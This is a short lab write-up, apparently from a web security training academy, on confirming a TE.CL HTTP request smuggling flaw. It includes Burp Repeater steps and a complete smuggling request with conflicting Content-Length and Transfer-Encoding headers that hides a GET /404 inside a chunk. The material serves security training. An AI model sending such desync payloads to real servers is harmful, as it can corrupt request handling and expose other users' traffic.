# HTTP request smuggling, confirming a TE.CL vulnerability via differential responses

## 1. Lab Overview

The back-end does not support chunked encoding, while the front-end does. A TE.CL probe can confirm the parser mismatch by causing a later request for `/404` to generate a differential response.

## 2. Objective

Use a chunked request whose content length makes the back-end consume only part of the queued request.

## 3. Walkthrough

### Prepare the differential probe

Send a request to `/` to Repeater, switch to HTTP/1.1, and disable automatic content-length updates.

![Initial TE.CL differential request](img/1.png)

### Smuggle a request for `/404`

Use a chunk size of `58` and a back-end content length of `4` so the second request remains available to the back-end parser:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Length: 4
Transfer-Encoding: chunked

58
GET /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

0
```

The back-end interprets the remaining bytes as a separate request and returns the differential 404 response.

![TE.CL differential response](img/2.png)
